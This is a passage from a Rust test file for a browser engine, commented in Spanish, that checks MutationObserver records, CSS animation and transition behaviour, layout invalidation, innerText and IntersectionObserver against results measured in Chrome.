    assert!(logs.contains(&"texto hola tras null") && logs.contains(&"comentario c") && logs.contains(&"template 1"), "{logs:?}");
    // El contenido de <template> no esta en el documento: no hay registro suyo (al entregar, la
    // plantilla ya tiene su hijo, como en Chrome).
    assert!(!logs.iter().any(|l| l.contains("dentro")), "{logs:?}");
    assert!(t.errors().is_empty(), "{:?}", t.errors());
}

#[test]
fn document_write_records_like_chrome() {
    // Lo escrito genera sus registros en el acto (takeRecords los ve, y el script escrito
    // tambien), aunque el observador se cree en el mismo script. Resultado medido en Chrome.
    let mut t = Test::scripted();
    let h = head("https://example.test/dir/page.html", "text/html; charset=utf-8");
    t.host.doc_url = "https://example.test/dir/page.html".into();
    t.page.load_document(&mut t.host, &h, t.script.clone());
    t.page.document_data(
        &mut t.host,
        br#"<!DOCTYPE html><body><p id=a></p><script>
window.log = [];
const fmt = rs => rs.map(r => (r.addedNodes.length ? 'add ' + [...r.addedNodes].map(n => n.nodeName.toLowerCase()).join('+') : '') + (r.removedNodes.length ? 'rem ' + [...r.removedNodes].map(n => n.nodeName.toLowerCase()).join('+') : '')).join(', ');
const mo = new MutationObserver(rs => log.push('cb: ' + fmt(rs)));
mo.observe(document.body, { childList: true, subtree: true });
document.write('<w></w>');
document.querySelector('w').remove();
log.push('take1: ' + fmt(mo.takeRecords()));
document.write('<x></x><script>log.push("escrito: " + fmt(mo.takeRecords()))<\/script>');
document.body.appendChild(document.createElement('y'));
log.push('take2: ' + fmt(mo.takeRecords()));
</script><p id=b></p><script>log.push('fin')</script>
"#,
    );
    t.page.document_end(&mut t.host, false);
    t.settle();
    assert_eq!(
        t.js("log.join(' | ')"),
        "take1: add w, rem w | escrito: add x, add script, add #text | take2: add y | cb: add p, add script, add #text | fin | cb: add #text"
    );
    assert!(t.errors().is_empty(), "{:?}", t.errors());
}

#[test]
fn selectedcontent_records_like_chrome() {
    // Ningun registro con nodos liberados (null): se vacia al entrar la opcion y se rellena al
    // cerrarse. Resultado medido en Chrome.
    let mut t = Test::scripted();
    let h = head("https://example.test/dir/page.html", "text/html; charset=utf-8");
    t.host.doc_url = "https://example.test/dir/page.html".into();
    t.page.load_document(&mut t.host, &h, t.script.clone());
    t.page.document_data(
        &mut t.host,
        br#"<!DOCTYPE html><body><script>
window.log = [];
const nm = n => n === null ? 'NULL' : n.nodeName.toLowerCase() + (n.nodeType === 3 ? '(' + n.data + ')' : '');
new MutationObserver(rs => { for (const r of rs) log.push(nm(r.target) + ':' + (r.addedNodes.length ? '+' + [...r.addedNodes].map(nm).join('+') : '') + (r.removedNodes.length ? '-' + [...r.removedNodes].map(nm).join('+') : '')); }).observe(document.body, { childList: true, subtree: true });
</script><select><button><selectedcontent>VIEJO</selectedcontent></button><option>uno<b>dos</b></option></select></body>
"#,
    );
    t.page.document_end(&mut t.host, false);
    t.settle();
    assert_eq!(
        t.js("log.join(' | ')"),
        "body:+select | select:+button | button:+selectedcontent | selectedcontent:+#text(VIEJO) | select:+option | selectedcontent:-#text(VIEJO) | option:+#text(uno) | option:+b | b:+#text(dos) | selectedcontent:+#text(uno)+b | body:+#text(\n)"
    );
}

#[test]
fn nodes_removed_by_the_parser_are_freed_after_their_records() {
    // Lo que quita el parser al rehacer `selectedcontent` se libera cuando mueren sus registros,
    // o en seguida si ningun observador mira ahi: el documento acaba con los mismos nodos.
    // 0: sin observador; 1: registros leidos; 2: un observador que no mira ahi (sin registros).
    let count = |mode: u8| {
        let mut t = Test::scripted();
        let h = head("https://example.test/dir/page.html", "text/html; charset=utf-8");
        t.host.doc_url = "https://example.test/dir/page.html".into();
        t.page.load_document(&mut t.host, &h, t.script.clone());
        let mut src = format!(
            "<!DOCTYPE html><body><script>if ({mode} == 1) new MutationObserver(rs => {{ for (const r of rs) r.removedNodes.length; }}).observe(document.body, {{ childList: true, subtree: true }}); if ({mode} == 2) new MutationObserver(() => {{}}).observe(document.head, {{ childList: true }});</script>"
        );
        for _ in 0..20 {
            src.push_str("<select><button><selectedcontent>VIEJO<b>x</b></selectedcontent></button><option>uno</option></select>");
        }
        t.page.document_data(&mut t.host, src.as_bytes());
        t.page.document_end(&mut t.host, false);
        t.settle();
        t.page.collect_garbage();
        t.page.document().unwrap().len()
    };
    let base = count(0);
    assert_eq!(count(1), base);
    assert_eq!(count(2), base);
}

#[test]
fn huge_chunks_deliver_every_parser_record() {
    // Un trozo con muchos nodos se entrega por lotes: no se pierde ningun registro.
    let mut t = Test::scripted();
    let h = head("https://example.test/dir/page.html", "text/html; charset=utf-8");
    t.host.doc_url = "https://example.test/dir/page.html".into();
    t.page.load_document(&mut t.host, &h, t.script.clone());
    t.page.document_data(&mut t.host, b"<!DOCTYPE html><body><script>window.n = 0; window.lotes = 0; new MutationObserver(ms => { lotes++; for (const m of ms) n += m.addedNodes.length; }).observe(document.body, { childList: true });</script>");
    let n = 100_000;
    t.page.document_data(&mut t.host, "<br>".repeat(n).as_bytes());
    assert_eq!(t.js("n"), n.to_string());
    assert!(t.js("lotes").parse::<usize>().unwrap() > 1);
    t.page.document_end(&mut t.host, false);
    t.settle();
    assert!(t.errors().is_empty(), "{:?}", t.errors());
}

#[test]
fn records_are_delivered_before_finish_parsing() {
    // Lo que inserta el parser al acabar (aqui el `<` suelto, texto solo al llegar el fin) se
    // encola en la tarea de `readystatechange` (interactive): llega tras ese evento y antes de
    // DOMContentLoaded. Resultado medido en Chrome.
    let mut t = Test::scripted();
    let h = head("https://example.test/dir/page.html", "text/html; charset=utf-8");
    t.host.doc_url = "https://example.test/dir/page.html".into();
    t.page.load_document(&mut t.host, &h, t.script.clone());
    t.page.document_data(&mut t.host, b"<!DOCTYPE html><body><script>window.log = []; new MutationObserver(ms => { for (const m of ms) for (const a of m.addedNodes) if (m.target.id) log.push(m.target.id + ':' + a.nodeName + ':' + document.readyState); }).observe(document.body, { childList: true, subtree: true }); document.addEventListener('readystatechange', () => log.push('rs:' + document.readyState)); document.addEventListener('DOMContentLoaded', () => log.push('dcl'));</script><p id=ultimo><");
    t.page.document_end(&mut t.host, false);
    t.settle();
    assert_eq!(t.js("log.join(' | ')"), "rs:interactive | ultimo:#text:interactive | dcl | rs:complete");
}

#[test]
fn parser_records_arrive_per_chunk_and_only_once_observed() {
    let mut t = Test::scripted();
    let h = head("https://example.test/dir/page.html", "text/html; charset=utf-8");
    t.host.doc_url = "https://example.test/dir/page.html".into();
    t.page.load_document(&mut t.host, &h, t.script.clone());
    // Lo insertado antes de observar no cuenta; lo de despues llega al acabar cada trozo, sin
    // esperar al siguiente.
    t.page.document_data(
        &mut t.host,
        b"<!DOCTYPE html><body><p id=antes></p><script>window.vistos = []; new MutationObserver(ms => { for (const m of ms) for (const n of m.addedNodes) if (n.id) vistos.push(n.id + ':' + (m.previousSibling ? m.previousSibling.nodeName : '-') + ':' + (m.nextSibling ? m.nextSibling.nodeName : '-')); }).observe(document.body, { childList: true });</script><p id=uno></p><script>vistos.push('script')</script>",
    );
    // Antes de cada script del parser hay un punto de control: ya ve el registro de `uno`.
    assert_eq!(t.js("vistos.join()"), "uno:SCRIPT:-,script");
    t.page.document_data(&mut t.host, b"<div id=dos><p id=nieto></p></div>");
    // Sin `subtree` el nieto no se ve.
    assert_eq!(t.js("vistos.join()"), "uno:SCRIPT:-,script,dos:SCRIPT:-");
    t.page.document_end(&mut t.host, false);
    t.settle();
    assert_eq!(t.js("vistos.join()"), "uno:SCRIPT:-,script,dos:SCRIPT:-");
    assert!(t.errors().is_empty(), "{:?}", t.errors());
}

/// Lo que un descendiente hereda de una animacion (o de una transicion) no le inicia
/// transiciones: el estilo base se calcula sin las animaciones de sus antepasados.
#[test]
fn inherited_animated_values_do_not_start_transitions() {
    let mut t = Test::scripted();
    t.load(
        "<!DOCTYPE html><style>@keyframes k{from{color:rgb(0,0,0)}to{color:rgb(250,250,250)}} #p{animation:k 10s linear infinite}
         #c, #n, #i{transition:color 100s} #o{opacity:.5;animation:none} #i{opacity:inherit;transition:opacity 100s}</style>
         <div id=p><div id=m><div id=c>c</div></div></div><div id=o><div id=i>i</div></div>
         <script>var runs = []; addEventListener('transitionrun', e => runs.push(e.target.id + ':' + e.propertyName));</script>",
    );
    t.paint();
    for i in 0..4 {
        t.tick(1000);
        t.js(&format!("p.title = '{i}'; c.title = '{i}'; getComputedStyle(c).color"));
        t.paint();
    }
    t.tick(20);
    // El nieto sigue a la animacion, sin retrasarse por una transicion propia.
    assert_eq!(t.js("getComputedStyle(c).color === getComputedStyle(p).color"), "true");
    assert_eq!(t.js("getComputedStyle(c).color !== 'rgb(0, 0, 0)'"), "true");
    // Lo mismo con `inherit` de algo que no se hereda, animado en el padre.
    t.js("o.style.animation = 'f 10s linear infinite'; var s = document.createElement('style'); s.textContent = '@keyframes f{from{opacity:.1}to{opacity:.9}}'; document.head.appendChild(s)");
    t.paint();
    for i in 0..3 {
        t.tick(1000);
        t.js(&format!("o.title = '{i}'; getComputedStyle(i).opacity"));
        t.paint();
    }
    assert_eq!(t.js("runs.filter(r => r === 'c:color' || r === 'n:color').length"), "0", "{}", t.js("runs.join()"));
    // Un cambio de verdad del descendiente si la inicia, desde lo que mostraba.
    t.js("c.style.color = 'rgb(1, 2, 3)'; getComputedStyle(c).color");
    t.tick(20);
    assert_eq!(t.js("runs.filter(r => r === 'c:color').length"), "1", "{}", t.js("runs.join()"));
}

/// Un cambio de `@keyframes` no recalcula a quien las usa: aun asi las animaciones detenidas
/// toman los fotogramas nuevos y las que esperaban su regla empiezan.
#[test]
fn keyframes_changes_reach_paused_and_waiting_animations() {
    let mut t = Test::scripted();
    t.load(
        "<!DOCTYPE html><style id=k>@keyframes k{from,to{opacity:.2}}</style><style>#a{animation:k 10s linear infinite paused} #b{animation:j 10s linear infinite}</style>
         <div id=a>a</div><div id=b>b</div>",
    );
    t.paint();
    assert_eq!((t.style("a", "opacity"), t.style("b", "opacity")), ("0.2".into(), "1".into()));
    t.js("k.textContent = '@keyframes k{from,to{opacity:.6}}'");
    t.paint();
    t.tick(20);
    assert_eq!(t.style("a", "opacity"), "0.6");
    t.js("var s = document.createElement('style'); s.textContent = '@keyframes j{from,to{opacity:.4}}'; document.head.appendChild(s)");
    t.paint();
    t.tick(20);
    assert_eq!(t.style("b", "opacity"), "0.4");
}

/// Quitar un elemento animado puede no recalcular ningun estilo: aun asi su animacion se
/// cancela y la pagina deja de pedir fotogramas por ella.
#[test]
fn removing_animated_elements_stops_the_frames() {
    let mut t = Test::scripted();
    t.load("<!DOCTYPE html><style>@keyframes k{from{opacity:.2}to{opacity:.8}} #a{animation:k 1s linear infinite}</style><div id=a>a</div><p id=p>p</p>");
    let frames = |t: &mut Test| {
        let before = t.host.frames;
        for _ in 0..5 {
            t.tick(100);
            t.paint();
        }
        t.host.frames - before
    };
    t.paint();
    assert!(frames(&mut t) > 0, "la animacion pide fotogramas");
    t.js("document.getElementById('a').remove()");
    t.paint();
    t.tick(20);
    assert_eq!(frames(&mut t), 0, "no se piden mas fotogramas");
}

/// La lista de `<use>` sigue a los que se mueven, salen y vuelven, a los de arboles de sombra
/// y a los ids que tambien tiene un elemento de HTML.
#[test]
fn moved_and_removed_use_elements_stay_tracked() {
    let red = |t: &mut Test| pixel(&raster(&t.paint(), 100, 100), 100, 20, 20) == (255, 0, 0);
    let mut t = Test::scripted();
    t.load(
        "<!DOCTYPE html><style>.r{fill:rgb(255,0,0)}</style><body style='margin:0'><div id=d><svg width=40 height=40 style='display:block'><use id=u href='#i' /></svg></div>
         <i id=i></i><svg style='display:none'><symbol id=i viewBox='0 0 10 10'><rect class=r width=10 height=10 /></symbol></svg><div id=h></div>",
    );
    assert!(red(&mut t), "el id lo tiene antes un elemento de HTML");
    t.js("var d = document.getElementById('d'), h = document.getElementById('h'), s = d.firstChild; s.remove()");
    assert!(!red(&mut t));
    t.js("d.appendChild(s)");
    assert!(red(&mut t), "vuelve al documento");
    t.js("document.body.insertBefore(s, d)");
    assert!(red(&mut t), "movido");
    // Dentro de un arbol de sombra no hay sprite que resolver: ni falla ni quita el del documento.
    t.js("var r = h.attachShadow({mode: 'open'}); r.innerHTML = \"<svg width=4 height=4><use href='#i'/></svg>\"; var x = r.firstChild");
    assert!(red(&mut t));
    t.js("x.remove(); r.appendChild(x); r.appendChild(x.firstChild)");
    assert!(red(&mut t));
    t.js("h.remove(); document.body.appendChild(h)");
    assert!(red(&mut t));
}

/// Como en Blink, un cambio de clase, de un `style` que solo pinta o de un atributo que solo mira
/// el estilo no coloca ninguna caja; lo que si la cambia, o se ve como contenido generado, si.
#[test]
fn style_only_attribute_changes_do_not_lay_out() {
    let mut t = Test::scripted();
    let cards: String = (0..40).map(|i| format!("<div id=c{i}><span>t</span></div>")).collect();
    t.load(&format!(
        "<!DOCTYPE html><style>.g{{display:grid;grid-template-columns:repeat(4,1fr)}} .w{{height:80px}} .x{{display:inline-block}}
         #x::after,.oculto::after{{content:attr(data-x)}} .sin::after{{content:none}} #c0{{width:100px;height:20px}}</style><body style='margin:0;font:16px/20px monospace'>
         <div class=g>{cards}</div><span id=x data-x=a></span><table><tr><td id=td>a</td><td>b</td></tr><tr><td>c</td><td>d</td></tr></table>
         <div style='height:3000px'></div>"
    ));
    t.paint();
    t.js("var c = document.getElementById('c0'), x = document.getElementById('x'), td = document.getElementById('td'); c.offsetWidth");
    let laid = t.page.boxes_laid_out();
    for change in [
        "c.title = 'q'",
        "c.className = 'otra'",
        "c.setAttribute('data-n', '1')",
        "c.setAttribute('aria-label', 'n')",
        "c.style.color = 'red'",
        "c.style.backgroundColor = 'rgb(0, 128, 0)'",
        "c.id = 'c0'",
    ] {
        t.js(&format!("{change}; c.offsetWidth"));
        assert_eq!(t.page.boxes_laid_out(), laid, "{change}");
    }
    // Lo que solo pinta se ve igualmente.
    assert!(fills(&t.paint(), GREEN).iter().any(|r| r.w == 100.0));
    // Lo que cambia la caja la coloca, y una sola vez por pasada en una pagina con barra: no todo.
    assert_eq!(t.js("c.className = 'w'; c.style.height = ''; c.style.width = '120px'; c.offsetWidth"), "120");
    assert!(t.page.boxes_laid_out() > laid);
    let before: f64 = t.js("x.offsetWidth").parse().unwrap();
    let wide: f64 = t.js("x.setAttribute('data-x', 'abcdefghij'); x.offsetWidth").parse().unwrap();
    assert!(wide > before * 5.0, "{before} {wide}");
    // Un texto generado que se quito y vuelve, con los estilos leidos entre medias y el layout sin
    // ver ninguno de los pasos, no se queda con el valor viejo.
    let wide: f64 = t.js("x.id = ''; x.className = 'oculto'; getComputedStyle(x, '::after').content; x.offsetWidth").parse().unwrap();
    let narrow_again: f64 = t
        .js("x.className = 'sin'; getComputedStyle(x, '::after').content; x.setAttribute('data-x', 'a'); x.className = 'oculto'; x.offsetWidth")
        .parse()
        .unwrap();
    assert!(narrow_again * 5.0 < wide, "{wide} {narrow_again}");
    let narrow: f64 = t.js("td.offsetWidth").parse().unwrap();
    let span: f64 = t.js("td.setAttribute('colspan', '2'); td.offsetWidth").parse().unwrap();
    assert!(span > narrow, "{narrow} {span}");
}

/// Una pagina larga conserva la barra del viewport entre pasadas (no coloca dos veces lo que
/// cambia) y la suelta cuando deja de hacer falta.
#[test]
fn long_pages_keep_the_viewport_scrollbar_between_layouts() {
    let mut t = Test::scripted();
    t.load("<!DOCTYPE html><body style='margin:0'><div id=a><p id=p>uno</p></div><div id=b style='height:3000px'></div>");
    t.paint();
    let width = "var p = document.getElementById('p'), b = document.getElementById('b'); document.getElementById('a').offsetWidth";
    assert_eq!(t.js(width), "785");
    let laid = t.page.boxes_laid_out();
    assert_eq!(t.js("p.textContent = 'dos'; document.getElementById('a').offsetWidth"), "785");
    let once = t.page.boxes_laid_out() - laid;
    // Cada caja cambiada se coloca una vez: raiz, body, #a, <p> y lo que este contenga.
    assert!(once <= 5, "{once} cajas");
    assert_eq!(t.js("b.style.height = '10px'; document.getElementById('a').offsetWidth"), "800");
    assert_eq!(t.js("b.style.height = '700px'; document.getElementById('a').offsetWidth"), "785");
    assert_eq!(t.js("b.style.height = '10px'; p.textContent = 'tres'; document.getElementById('a').offsetWidth"), "800");
}

/// Cada cambio de titulo se avisa una vez. Antes salia dos veces, y la copia podia llegar cuando
/// quien escucha ya esperaba el titulo de otra pagina.
#[test]
fn each_title_change_is_told_once() {
    let mut t = Test::scripted();
    t.load("<!DOCTYPE html><title>espera</title><script>document.title = 'fin'</script>");
    assert_eq!(t.host.titles, ["espera", "fin"]);
    t.js("document.title = 'otra'");
    t.settle();
    t.js("document.querySelector('title').textContent = 'mas'");
    t.settle();
    assert_eq!(t.host.titles, ["espera", "fin", "otra", "mas"]);
}

/// Tras volver en el historial dentro del mismo documento se cuenta el titulo que ponga la pagina,
/// aunque sea el ultimo contado: la entrada a la que se vuelve puede estar mostrando otro.
#[test]
fn a_title_set_after_a_history_traversal_is_told_again() {
    let mut t = Test::scripted();
    t.load("<!DOCTYPE html><title>a</title><script>onpopstate = () => { document.title = 'b' }</script>");
    t.js("history.pushState(null, '', '?dos')");
    t.settle();
    t.js("document.title = 'b'");
    t.settle();
    assert_eq!(t.host.titles, ["a", "b"]);
    t.page.restore_same_document(&mut t.host, "https://example.test/dir/page.html", 0);
    t.settle();
    assert_eq!(t.host.titles, ["a", "b", "b"]);
    // Sin otro viaje, repetirlo no lo cuenta de nuevo.
    t.js("document.title = 'b'");
    t.settle();
    assert_eq!(t.host.titles, ["a", "b", "b"]);
}

/// Con la fuente de la raiz animada, los `rem` del estilo base usan la de sin animar: lo que la
/// animacion mueve no inicia transiciones, y lo que cambia la pagina si.
#[test]
fn animated_root_font_does_not_start_rem_transitions() {
    let mut t = Test::scripted();
    t.load(
        "<!DOCTYPE html><style>@keyframes f{from{font-size:20px} to{font-size:40px}} html{font-size:10px;animation:f 200s linear}
         html.quieta{animation:none} #d{width:10rem;height:1rem;transition:width 200s,height 200s} p{font-size:16px;margin:0}
         #e{width:2rem;height:5px;transition:width 200s}</style><body style='margin:0'><div id=d></div><p><span id=s><b id=e style='display:block'></b></span></p>
         <script>var log = []; addEventListener('transitionrun', e => log.push(e.target.id + ' ' + e.propertyName), true);</script>",
    );
    t.paint();
    for _ in 0..4 {
        t.tick(1000);
        t.paint();
    }
    assert_eq!(t.js("log.join()"), "");
    // La animacion si llega a los descendientes, tambien bajo quien fija su fuente.
    assert!(t.rect("d")[2] >= 200.0, "{:?}", t.rect("d"));
    assert!(t.rect("e")[2] >= 40.0, "{:?}", t.rect("e"));
    // La fuente de debajo cambia con la animacion puesta: los descendientes se enteran, y un
    // cambio posterior de ellos no parte de una base vieja.
    t.js("document.documentElement.style.fontSize = '12px'");
    t.tick(100);
    t.paint();
    t.js("log.length = 0; document.getElementById('e').setAttribute('data-x', '1'); document.getElementById('e').style.color = 'red'");
    t.tick(100);
    t.paint();
    assert_eq!(t.js("log.join()"), "");
    t.js("document.getElementById('d').style.width = '30rem'");
    t.tick(100);
    t.paint();
    assert_eq!(t.js("log.join()"), "d width");
}

/// Las barras conservadas entre pasadas siguen al zoom de la pagina, que cambia su ancho.
#[test]
fn kept_scrollbars_follow_the_zoom() {
    let mut t = Test::scripted();
    t.load("<!DOCTYPE html><body style='margin:0'><div id=a><p>uno</p></div><div id=b style='height:3000px'></div>");
    t.paint();
    let width = |t: &mut Test| t.js("document.getElementById('a').offsetWidth");
    assert_eq!(width(&mut t), "785");
    for (zoom, expected) in [(2.0, "393"), (0.5, "1570"), (1.0, "785")] {
        t.page.set_zoom(&mut t.host, zoom);
        assert_eq!(width(&mut t), expected, "zoom {zoom}");
        t.js("document.querySelector('p').textContent = 'dos'");
        assert_eq!(width(&mut t), expected, "zoom {zoom}, tras otra pasada");
    }
    // Y se sueltan tambien con zoom.
    t.page.set_zoom(&mut t.host, 2.0);
    assert_eq!(width(&mut t), "393");
    t.js("document.getElementById('b').style.height = '10px'");
    assert_eq!(width(&mut t), "400");
}

/// Lo que cambia la colocacion sin cambiar ninguna propiedad calculada: el `display` especificado
/// de una caja fuera de flujo (su posicion estatica) y entrar en la capa superior (su bloque
/// contenedor).
#[test]
fn static_position_and_top_layer_changes_lay_out() {
    let mut t = Test::scripted();
    t.load(
        "<!DOCTYPE html><style>#a,#p{position:absolute;margin:0;border:0;padding:0;width:10px;height:10px;inset:auto}
         #p{display:block;top:5px;left:5px}</style><body style='margin:0;line-height:0'><div style='position:relative'>
         <div style='width:100px;height:50px;display:inline-block'></div><div id=a style='display:inline'></div></div>
         <div style='position:relative;margin:40px'><div id=p popover=manual></div></div>",
    );
    t.paint();
    assert_eq!(t.rect("a")[..2], [100.0, 0.0]);
    t.js("document.getElementById('a').style.display = 'block'");
    t.paint();
    assert_eq!(t.rect("a")[..2], [0.0, 50.0]);
    assert_eq!(t.rect("p")[..2], [45.0, 95.0]);
    t.js("document.getElementById('p').showPopover()");
    t.paint();
    assert_eq!(t.rect("p")[..2], [5.0, 5.0]);
}

/// Como en Chrome, una caja que deja de desplazar pierde su desplazamiento.
#[test]
fn boxes_that_stop_scrolling_forget_their_offset() {
    let mut t = Test::scripted();
    t.load("<!DOCTYPE html><style>.s{overflow:auto;height:20px}</style><div id=d class=s><div style='height:100px'></div></div>");
    t.paint();
    assert_eq!(t.js("var d = document.getElementById('d'); d.scrollTop = 30; d.scrollTop"), "30");
    assert_eq!(t.js("d.className = ''; d.offsetTop; d.scrollTop"), "0");
    assert_eq!(t.js("d.className = 's'; d.offsetTop; d.scrollTop"), "0");
}

/// La opcion que un script elige con `option.selected` o `selectedIndex` es la que se pinta.
#[test]
fn a_select_shows_the_option_a_script_picks() {
    let page = |first: &str, second: &str| {
        format!(
            "<!DOCTYPE html><body style='margin:0;font:16px sans-serif'>\
             <select id=a style='display:block;width:200px'><option>uno uno</option><option {first}>dos dos</option></select>\
             <select id=b style='display:block;width:200px'><option>tres</option><option {second}>cuatro</option></select>"
        )
    };
    let shot = |t: &mut Test| raster(&t.paint(), W, H);
    let mut t = Test::scripted();
    t.load(&page("selected", "selected"));
    let want = shot(&mut t);
    t.load(&page("", ""));
    let before = shot(&mut t);
    assert_ne!(before, want, "las dos elecciones se ven distintas");
    t.js("a.options[1].selected = true; b.selectedIndex = 1; 0");
    assert_eq!(shot(&mut t), want);

    // Tambien si las opciones se eligen antes de entrar en la lista, al quitar o poner otras y
    // con el atributo cuando un script ya habia tocado la lista.
    t.load(&page("", ""));
    t.js("for (const [s, first, second] of [[a, 'uno uno', 'dos dos'], [b, 'tres', 'cuatro']]) {\n\
            const o = document.createElement('option'); o.textContent = second; o.selected = true;\n\
            s.textContent = ''; s.add(new Option(first)); s.add(o);\n\
          } 0");
    assert_eq!(shot(&mut t), want);
    t.js("a.selectedIndex = 0; b.selectedIndex = 0; 0");
    assert_eq!(shot(&mut t), before);
    t.js("a.options[1].selected = true; a.options[0].remove(); a.add(new Option('uno uno'), 0); b.add(new Option('x'), 0); b.options[2].selected = true; 0");
    assert_eq!(shot(&mut t), want);
    t.load(&page("", ""));
    t.js("for (const s of [a, b]) { s.add(new Option('z')); s.remove(2); } 0");
    assert_eq!(shot(&mut t), before);
    t.js("a.options[1].setAttribute('selected', ''); b.options[1].defaultSelected = true; 0");
    assert_eq!(shot(&mut t), want);
    // Y al reiniciar el formulario.
    t.load("<!DOCTYPE html><body style='margin:0'><form id=f><input id=i value=antes style='width:200px'></form>");
    let fresh = shot(&mut t);
    t.js("i.value = 'despues'; 0");
    assert_ne!(shot(&mut t), fresh);
    t.js("f.reset(); 0");
    assert_eq!(shot(&mut t), fresh);
}

/// `innerText` sigue los estilos: lo oculto no sale, los bloques y las celdas separan, y los
/// espacios se colapsan como al pintar. Lo esperado es lo que da Chrome.
#[test]
fn inner_text_follows_the_rendering() {
    let cases: &[(&str, &str)] = &[
        (r#"a <span style="display:none">x</span> b"#, r"a b"),
        (r#"a<span style="visibility:hidden">x<b style="visibility:visible">y</b>z</span>b"#, r"ayb"),
        (r#"<p>one</p><p>two</p>"#, r"one\n\ntwo"),
        (r#"  <div>a</div>  <div>b</div>  "#, r"a\nb"),
        (r#"<table> <caption>cap</caption> <tr> <td>a</td> <td>b</td> </tr> <tr> <td>c</td> <td></td> </tr> </table>"#, r"cap\na\tb\nc\t"),
        (r#"<span style="text-transform:uppercase">abc <span style="text-transform:capitalize">hello world</span></span>"#, r"ABC Hello World"),
        (r#"<div style="white-space:pre">a  b&#10; c </div>"#, r"a  b\n c "),
        (r#"<div style="white-space:pre-line">  a   b&#10;   c  </div>"#, r"a b\nc"),
        (r#"<details><summary>s</summary>hidden</details>t"#, r"s\nt"),
        (r#"a<br>b<br>"#, r"a\nb\n"),
        (r#"q<select><option>a</option><optgroup label=g><option>b</option></optgroup></select>r"#, r"q\na\nb\nr"),
        (
            r#"a<img alt=x>b<input value=v>c<textarea>ta</textarea>d<canvas>cv</canvas>e<video>vd</video>f<iframe>if</iframe>g<object>ob</object>h<audio controls>au</audio>i"#,
            r"abcdefgobhi",
        ),
        (r#"<span style="display:inline-block">a</span> <span style="display:inline-block"> b </span>"#, r"a b"),
        (r#"<div style="display:flex"><span>a</span> <span>b</span></div>"#, r"a\nb"),
        (r#"k<span style="float:left">f</span>l<span style="position:absolute">m</span>n"#, r"k\nf\nl\nm\nn"),
        (r#"<ul><li>a</li><li>b</li></ul>"#, r"a\nb"),
        (r#"a <span style="display:contents">b</span> c <div style="display:contents">d</div> e"#, r"a b c d e"),
        (r#"<div style="content-visibility:hidden"><span>x</span></div>y"#, r"y"),
        (r#"<span> a </span><span> b </span>"#, r"a b"),
        (r#"<div hidden=until-found>u</div>v"#, r"v"),
        (
            r#"<table><tr style="display:none"><td>a</td></tr><tr><td>b</td><td style="display:none">c</td></tr><tr style="visibility:collapse"><td>d</td></tr></table>"#,
            r"b\n",
        ),
        (r#"a<p></p>b"#, r"a\n\nb"),
        (r#"<div style="width:0;height:0;overflow:hidden;opacity:0">x</div>"#, r"x"),
        (r#"<span>a </span> <span> b</span><span style="display:block"> c </span> d "#, r"a b\nc\nd"),
        (r#"<div></div><span></span>x<div> </div>"#, r"x"),
        (r#"a <span></span> b <img> c <br> d "#, r"a b  c\nd"),
        (r#"<div id=host></div>z"#, r"light\nz"),
        (r#"<svg width=20 height=20><title>tt</title><text x=0 y=10>sv</text></svg>w"#, r"sv\nw"),
        (r#"<span style="display:inline-table">it</span>a<span style="display:table-cell">tc</span><span style="display:table-cell">td</span>"#, r"itatc\ttd"),
        (r#"<ruby>k<rp>(</rp><rt>r</rt><rp>)</rp></ruby>"#, r"kr"),
        (r#"<div style="display:grid"><a>g1</a><a>g2</a></div>"#, r"g1\ng2"),
        (r#"<fieldset><legend>lg</legend>fs</fieldset>"#, r"lg\nfs"),
        (r#"a<noscript>ns</noscript><script></script><style></style><template>tp</template>b"#, r"ab"),
        (r#"<dialog>dd</dialog><dialog open>op</dialog>"#, r"op"),
        (r#"<div style="visibility:hidden">h<span style="visibility:visible">i</span></div>"#, r"i"),
        (r#"<span style="white-space:pre">a </span> b "#, r"a  b"),
    ];
    let body: String = cases.iter().enumerate().map(|(i, c)| format!("<div id=c{i}>{}</div>", c.0)).collect();
    let mut t = Test::scripted();
    t.load(&format!(
        "<!DOCTYPE html><body>{body}<div id=none style='display:none'>x <p>y</p></div>\
         <script>host.attachShadow({{mode:'open'}}).innerHTML = '<span>sh </span><slot></slot>'; host.textContent = 'light';</script>"
    ));
    for (i, (html, want)) in cases.iter().enumerate() {
        let got = t.js(&format!("JSON.stringify(c{i}.innerText).slice(1, -1)"));
        assert_eq!(&got, want, "{html}");
    }
    // Lo que no se pinta, y lo que esta fuera del documento, da su `textContent`.
    assert_eq!(t.js("none.innerText + '|' + none.lastChild.innerText"), "x y|y");
    assert_eq!(t.js("let d = document.createElement('div'); d.innerHTML = 'a <p>b</p>'; d.innerText"), "a b");
}

/// La raiz implicita de `IntersectionObserver` es el viewport sin sus barras, como
/// `clientWidth`, tambien para los porcentajes de `rootMargin`; en un marco es el de la pestana,
/// que le dice quien lo contiene, y no el suyo.
#[test]
fn the_implicit_intersection_root_is_the_viewport_without_its_scrollbars() {
    let observe = "var seen = []; for (const m of ['0px', '10px 10px 10px 10%']) new IntersectionObserver(e => seen.push(e[0].rootBounds), { rootMargin: m }).observe(document.getElementById('a')); 0";
    for height in [3000, 10] {
        let mut t = Test::scripted();
        t.load(&format!("<!DOCTYPE html><body style='margin:0'><div id=a style='height:{height}px'></div>"));
        t.js(observe);
        run_on_demand(&mut t, 20);
        let got = t.js("const w = document.documentElement.clientWidth, h = document.documentElement.clientHeight; JSON.stringify([seen[0].width - w, seen[0].height - h, seen[1].width - (w + w / 10 + 10), seen[1].height - (h + 20), innerWidth - w])");
        let bar = if height > 1000 { 15 } else { 0 };
        assert_eq!(got, format!("[0,0,0,0,{bar}]"), "alto {height}");
    }
    let mut t = Test::scripted();
    t.page.set_frame(FrameOptions { depth: 1, origin: "https://padre.test".into(), ..Default::default() });
    t.load("<!DOCTYPE html><body style='margin:0'><div id=a style='height:3000px'></div>");
    t.js(observe);
    // Sin saber donde queda no se avisa de nada.
    run_on_demand(&mut t, 20);
    assert_eq!(t.js("seen.length"), "0");
    let tab = sillar_gfx::IRect::new(0, 0, 640, 400);
    t.page.set_sight(&mut t.host, None, Some(FramePlace { shown: Some(tab), clip: Some(tab), root: Some(tab), near: true }));
    run_on_demand(&mut t, 20);
    assert_eq!(t.js("seen.map(r => `${r.width}x${r.height}`).join(' ')"), "640x400 714x420");
}

/// `scrollbar-width` de la raiz es el de la barra del viewport: sin barra, `clientWidth` no
/// resta nada, tambien al cambiarlo desde un script.
#[test]
fn the_root_scrollbar_width_applies_to_the_viewport() {
    let mut t = Test::scripted();
    t.load("<!DOCTYPE html><style>html { scrollbar-width: none }</style><body style='margin:0'><div style='height:2000px'></div>");
